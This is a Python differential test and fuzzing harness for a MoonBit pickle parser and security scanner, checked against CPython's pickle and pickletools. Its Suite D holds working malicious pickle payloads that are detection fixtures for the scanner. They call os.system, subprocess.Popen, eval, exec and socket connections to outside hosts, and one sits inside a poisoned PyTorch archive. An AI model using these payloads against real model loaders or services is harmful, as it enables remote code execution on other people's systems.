#!/usr/bin/env python3
"""
MoonPickle <-> CPython 3.14 Live Differential Verification & Fuzzing Harness.

Verifies:
  1. Suite A: Cross-protocol value decoding parity across CPython Protocols 0..5.
  2. Suite B: Opcode-by-opcode disassembler parity against `pickletools.genops()`.
  3. Suite C: Bidirectional roundtrip (MoonBit Protocol 4 encoder -> CPython `pickle.loads()`).
  4. Suite D: Red-Team CWE-502 exploit & PyTorch ZIP archive security corpus (TP=100%, FP=0%).
  5. Suite E: Byte-mutation fuzzing crash-freedom check (zero panics on corrupted inputs).
"""

import io
import json
import math
import os
import pickle
import pickletools
import random
import shutil
import subprocess
import sys
import tempfile
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
MOON = os.path.join(os.path.expanduser("~"), ".moon", "bin", "moon.exe")
if not os.path.exists(MOON):
    MOON = "moon"

# Build the CLI once before running hundreds of differential invocations.
def build_cli():
    r = subprocess.run(
        [MOON, "build", "--release", "cmd/moonpickle"],
        cwd=ROOT,
        capture_output=True,
        text=True,
    )
    if r.returncode != 0:
        print("CLI build failed:\n", r.stdout, r.stderr)
        sys.exit(1)
    # Locate built wasm artifact and run via moonrun for fast startup!
    wasm_path = os.path.join(ROOT, "_build", "wasm", "release", "build", "cmd", "moonpickle", "moonpickle.wasm")
    moonrun = os.path.join(os.path.expanduser("~"), ".moon", "bin", "moonrun.exe")
    if os.path.exists(wasm_path) and os.path.exists(moonrun):
        return [moonrun, wasm_path, "--"]
    return [MOON, "run", "--release", "cmd/moonpickle", "--"]


def run_cli(runner, args):
    return subprocess.run(
        runner + args,
        cwd=ROOT,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
    )


def py_to_expected_json(obj):
    if obj is None:
        return None
    if isinstance(obj, bool):
        return obj
    if isinstance(obj, int):
        if -9007199254740991 <= obj <= 9007199254740991:
            return obj
        return {"$type": "bigint", "value": str(obj)}
    if isinstance(obj, float):
        if math.isnan(obj):
            return {"$type": "float", "value": "NaN"}
        if math.isinf(obj):
            return {"$type": "float", "value": "Infinity" if obj > 0 else "-Infinity"}
        return obj
    if isinstance(obj, str):
        return obj
    if isinstance(obj, bytes):
        return {"$type": "bytes", "data": list(obj)}
    if isinstance(obj, bytearray):
        return {"$type": "bytearray", "data": list(obj)}
    if isinstance(obj, list):
        return [py_to_expected_json(x) for x in obj]
    if isinstance(obj, tuple):
        return {"$type": "tuple", "items": [py_to_expected_json(x) for x in obj]}
    if isinstance(obj, dict):
        if all(isinstance(k, str) for k in obj.keys()):
            return {k: py_to_expected_json(v) for k, v in obj.items()}
        return {"$type": "dict", "entries": [[py_to_expected_json(k), py_to_expected_json(v)] for k, v in obj.items()]}
    if isinstance(obj, set):
        return {"$type": "set", "items": [py_to_expected_json(x) for x in obj]}
    if isinstance(obj, frozenset):
        return {"$type": "frozenset", "items": [py_to_expected_json(x) for x in obj]}
    raise TypeError(f"Unsupported type: {type(obj)}")


def values_equal(actual, expected):
    if isinstance(expected, dict) and expected.get("$type") in ("set", "frozenset"):
        if not isinstance(actual, dict) or actual.get("$type") != expected["$type"]:
            return False
        a_items = sorted(json.dumps(x, sort_keys=True) for x in actual.get("items", []))
        e_items = sorted(json.dumps(x, sort_keys=True) for x in expected.get("items", []))
        return a_items == e_items
    if isinstance(expected, dict) and isinstance(actual, dict):
        if set(actual.keys()) != set(expected.keys()):
            return False
        return all(values_equal(actual[k], expected[k]) for k in expected)
    if isinstance(expected, list) and isinstance(actual, list):
        if len(actual) != len(expected):
            return False
        return all(values_equal(a, e) for a, e in zip(actual, expected))
    if isinstance(expected, (int, float)) and isinstance(actual, (int, float)) and not isinstance(expected, bool) and not isinstance(actual, bool):
        if expected == actual:
            return True
        if expected != 0:
            return abs(actual - expected) / abs(expected) < 1e-12
        return abs(actual - expected) < 1e-12
    return actual == expected


def main():
    runner = build_cli()
    tmp = tempfile.mkdtemp(prefix="moonpickle_diff_")
    summary = {
        "python_version": sys.version.split()[0],
        "suite_a": {"passed": 0, "failed": 0, "failures": []},
        "suite_b": {"passed": 0, "failed": 0, "failures": []},
        "suite_c": {"passed": 0, "failed": 0, "failures": []},
        "suite_d": {"passed": 0, "failed": 0, "failures": []},
        "suite_e": {"passed": 0, "failed": 0, "failures": []},
    }

    try:
        # ------------------------------------------------------------------
        # Suite A & B & C: 25 diverse Python values x 6 protocols (0..5)
        # ------------------------------------------------------------------
        cases = [
            ("none", None),
            ("true", True),
            ("false", False),
            ("zero", 0),
            ("small_pos", 42),
            ("u8_max", 255),
            ("u16_max", 65535),
            ("neg_one", -1),
            ("i32_min", -2147483648),
            ("i32_max", 2147483647),
            ("u64_edge", 1 << 64),
            ("neg_big", -(1 << 130) - 123456789),
            ("pos_big", (1 << 200) + 9876543210123456789),
            ("float_pi", 3.141592653589793),
            ("float_neg_tiny", -1.25e-120),
            ("float_nan", float("nan")),
            ("float_inf", float("inf")),
            ("float_ninf", float("-inf")),
            ("ascii_str", "hello world\n\t\"'\\"),
            ("tricky_escapes", r"\u0041 \\u0041 \\\u0041 \U0001f319 \n \r \x41"),
            ("unicode_cjk_emoji", "你好 MoonBit 🌙🚀𝄞 café \\u1234"),
            ("long_str_500", "MoonBit-" * 80),
            ("long_bytes_400", bytes(range(256)) + b"\xaa\xbb" * 72),
            ("huge_bigint_long4", (1 << 2200) + 1234567890123456789),
            ("neg_huge_bigint_long4", -(1 << 2200) - 987654321),
            ("empty_list", []),
            ("nested_list", [1, [2, [3, "four"]], True, None]),
            ("tuples_01234", [(), (1,), (1, 2), (1, 2, 3), (1, 2, 3, 4)]),
            ("mixed_dict", {"a": 1, "b": [2.5, False], "c": {"nested": "ok"}}),
            ("int_key_dict", {1: "one", 2: "two"}),
            ("raw_bytes", b"\x00\x01\x02hello\xfe\xff"),
            ("bytearray_p5", bytearray(b"\x00\x7f\x80\xffmoon")),
            ("set_vals", {1, 2, 3}),
            ("frozenset_vals", frozenset(["x", "y", "z"])),
        ]
        shared = [1, 2, 3]
        cases.append(("shared_dag_refs", [shared, shared, {"ref": shared}]))

        sample_blobs = []

        for name, obj in cases:
            for proto in range(0, 6):
                # Protocol 0-2 encode bytes via _codecs.encode/REDUCE; skip strict pure-data Suite A/C check for bytes/sets in proto < 3/4
                blob = pickle.dumps(obj, protocol=proto)
                if len(sample_blobs) < 30:
                    sample_blobs.append((f"{name}_p{proto}", blob))
                fpath = os.path.join(tmp, f"{name}_p{proto}.pkl")
                with open(fpath, "wb") as f:
                    f.write(blob)

                # Suite B: Opcode-by-opcode parity with pickletools.genops()
                py_ops = [(pos, op.name) for op, _arg, pos in pickletools.genops(blob)]
                r_ops = run_cli(runner, ["genops", fpath])
                if r_ops.returncode != 0:
                    summary["suite_b"]["failed"] += 1
                    summary["suite_b"]["failures"].append(f"{name}/p{proto}: cli error {r_ops.stderr.strip()}")
                else:
                    mb_ops = [(int(x["offset"]), x["name"]) for x in json.loads(r_ops.stdout)]
                    if mb_ops == py_ops:
                        summary["suite_b"]["passed"] += 1
                    else:
                        summary["suite_b"]["failed"] += 1
                        summary["suite_b"]["failures"].append(f"{name}/p{proto}: mismatch py={py_ops[:6]} mb={mb_ops[:6]}")

                # Suite A: Pure value parity (note: bytes in proto<3 and set/frozenset in proto<4 use GLOBAL/REDUCE in CPython)
                pure_in_proto = True
                if isinstance(obj, bytes) and proto < 3:
                    pure_in_proto = False
                if isinstance(obj, bytearray) and proto < 5:
                    pure_in_proto = False
                if isinstance(obj, (set, frozenset)) and proto < 4:
                    pure_in_proto = False

                if pure_in_proto:
                    r_ins = run_cli(runner, ["inspect", "--format", "json", fpath])
                    if r_ins.returncode != 0:
                        summary["suite_a"]["failed"] += 1
                        summary["suite_a"]["failures"].append(f"{name}/p{proto}: {r_ins.stderr.strip()}")
                    else:
                        got = json.loads(r_ins.stdout)["value"]
                        exp = py_to_expected_json(obj)
                        if values_equal(got, exp):
                            summary["suite_a"]["passed"] += 1
                        else:
                            summary["suite_a"]["failed"] += 1
                            summary["suite_a"]["failures"].append(f"{name}/p{proto}: got={got!r} exp={exp!r}")

                # Suite C: Bidirectional roundtrip (MoonBit Protocol 4 encode -> CPython pickle.loads)
                if proto == 4 and not isinstance(obj, bytearray):
                    r_rt = run_cli(runner, ["roundtrip", fpath])
                    if r_rt.returncode != 0:
                        summary["suite_c"]["failed"] += 1
                        summary["suite_c"]["failures"].append(f"{name}: {r_rt.stderr.strip()}")
                    else:
                        re_bytes = bytes.fromhex(r_rt.stdout.strip())
                        py_back = pickle.loads(re_bytes)
                        if isinstance(obj, float) and math.isnan(obj):
                            ok = isinstance(py_back, float) and math.isnan(py_back)
                        else:
                            ok = py_back == obj and type(py_back) is type(obj)
                        if ok:
                            summary["suite_c"]["passed"] += 1
                        else:
                            summary["suite_c"]["failed"] += 1
                            summary["suite_c"]["failures"].append(f"{name}: py_back={py_back!r} != orig={obj!r}")

        # Special cyclic list & cyclic dict tests (CPython Protocol 4)
        cyc_list = []
        cyc_list.append(cyc_list)
        cyc_path = os.path.join(tmp, "cycle_list.pkl")
        with open(cyc_path, "wb") as f:
            f.write(pickle.dumps(cyc_list, protocol=4))
        r_cyc = run_cli(runner, ["inspect", "--format", "json", cyc_path])
        if r_cyc.returncode == 0 and json.loads(r_cyc.stdout)["cycle_detected"] is True:
            summary["suite_a"]["passed"] += 1
        else:
            summary["suite_a"]["failed"] += 1
            summary["suite_a"]["failures"].append(f"cycle_list: {r_cyc.stdout} {r_cyc.stderr}")

        # ------------------------------------------------------------------
        # Suite D: Red-Team CWE-502 Exploit & PyTorch ZIP Corpus
        # ------------------------------------------------------------------
        red_team = [
            ("benign_dict_strict", pickle.dumps({"weights": [1.0, 2.0]}, protocol=4), "strict", "SAFE"),
            ("rce_os_system", b"cos\nsystem\n(S'id'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_posix_system", b"cposix\nsystem\n(S'whoami'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_subprocess_popen", b"csubprocess\nPopen\n((S'sh'\nltR.", "pytorch", "MALICIOUS"),
            ("rce_builtins_eval", b"cbuiltins\neval\n(S'__import__(\"os\").system(\"id\")'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_builtins_exec", b"cbuiltins\nexec\n(S'import os'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_builtins_import", b"cbuiltins\n__import__\n(S'os'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_runpy", b"crunpy\nrun_module\n(S'http.server'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_torch_hub", b"ctorch.hub\nload\n(S'evil/repo'\nS'm'\ntR.", "pytorch", "MALICIOUS"),
            ("rce_stealth_pop", b"cos\nsystem\n\x8c\x02id\x85R0}.", "pytorch", "MALICIOUS"),
            ("gadget_getattr_chain", b"cbuiltins\ngetattr\n(cbuiltins\nobject\n\x8c\x04evaltR(\x8c\x031+1tR.", "pytorch", "MALICIOUS"),
            ("gadget_attrgetter", b"coperator\nattrgetter\n(\x8c\x06systemtR.", "pytorch", "MALICIOUS"),
            ("exfil_socket", b"csocket\ncreate_connection\n((S'1.2.3.4'\nI80\nttR.", "pytorch", "MALICIOUS"),
            ("exfil_webbrowser", b"cwebbrowser\nopen\n(S'http://evil'\ntR.", "pytorch", "MALICIOUS"),
            ("ext1_abuse", b"\x80\x02\x82\x01(S'arg'\ntR.", "pytorch", "MALICIOUS"),
            ("polyglot_two_streams", b"\x80\x04}." + b"cos\nsystem\n\x8c\x02id\x85R.", "pytorch", "MALICIOUS"),
        ]

        # Add clean PyTorch .pt ZIP archive & poisoned PyTorch .pt ZIP archive!
        clean_pt_buf = io.BytesIO()
        with zipfile.ZipFile(clean_pt_buf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("model/version", "3\n")
            zf.writestr("model/data.pkl", pickle.dumps({"epoch": 5, "loss": 0.123}, protocol=4))
        red_team.append(("pytorch_zip_clean", clean_pt_buf.getvalue(), "pytorch", "SAFE"))

        poisoned_pt_buf = io.BytesIO()
        with zipfile.ZipFile(poisoned_pt_buf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("model/version", "3\n")
            zf.writestr("model/data.pkl", b"cos\nsystem\n\x8c\x06whoami\x85R0}.")
        red_team.append(("pytorch_zip_poisoned", poisoned_pt_buf.getvalue(), "pytorch", "MALICIOUS"))

        for case_name, payload, policy, expected_verdict in red_team:
            fpath = os.path.join(tmp, f"rt_{case_name}.bin")
            with open(fpath, "wb") as f:
                f.write(payload)
            r_sc = run_cli(runner, ["scan", "--policy", policy, "--format", "json", fpath])
            if r_sc.returncode != 0:
                summary["suite_d"]["failed"] += 1
                summary["suite_d"]["failures"].append(f"{case_name}: cli error {r_sc.stderr.strip()}")
            else:
                verdict = json.loads(r_sc.stdout)["verdict"]
                if verdict == expected_verdict:
                    summary["suite_d"]["passed"] += 1
                else:
                    summary["suite_d"]["failed"] += 1
                    summary["suite_d"]["failures"].append(f"{case_name}: got={verdict} expected={expected_verdict}")

        # ------------------------------------------------------------------
        # Suite E: 150 Mutation Fuzzing Cases (Zero-Panic Crash Freedom)
        # ------------------------------------------------------------------
        rng = random.Random(20261128)
        for idx in range(150):
            _, seed_blob = rng.choice(sample_blobs)
            mut = bytearray(seed_blob)
            op = rng.choice(["truncate", "flip", "insert", "random"])
            if op == "truncate" and len(mut) > 1:
                mut = mut[: rng.randint(0, len(mut) - 1)]
            elif op == "flip" and len(mut) > 0:
                for _ in range(rng.randint(1, 4)):
                    pos = rng.randrange(len(mut))
                    mut[pos] ^= rng.randint(1, 255)
            elif op == "insert":
                pos = rng.randint(0, len(mut))
                mut[pos:pos] = bytes(rng.getrandbits(8) for _ in range(rng.randint(1, 8)))
            else:
                mut = bytearray(rng.getrandbits(8) for _ in range(rng.randint(0, 64)))

            fpath = os.path.join(tmp, f"fuzz_{idx}.bin")
            with open(fpath, "wb") as f:
                f.write(bytes(mut))
            r_fz = run_cli(runner, ["scan", "--policy", "strict", "--format", "json", fpath])
            # Either valid scan output (rc=0) or clean handled PickleError (rc!=0 without Wasm trap/unreachable!)
            combined = (r_fz.stdout + r_fz.stderr).lower()
            crashed = ("unreachable" in combined) or ("panic" in combined) or ("index out of bounds" in combined) or ("abort" in combined)
            if not crashed:
                summary["suite_e"]["passed"] += 1
            else:
                summary["suite_e"]["failed"] += 1
                summary["suite_e"]["failures"].append(f"fuzz_{idx} ({op}): {r_fz.stderr.strip()[:160]}")

    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    print(json.dumps(summary, indent=2, ensure_ascii=False))
    total_fail = sum(summary[k]["failed"] for k in ("suite_a", "suite_b", "suite_c", "suite_d", "suite_e"))
    if total_fail > 0:
        sys.exit(1)


if __name__ == "__main__":
    main()
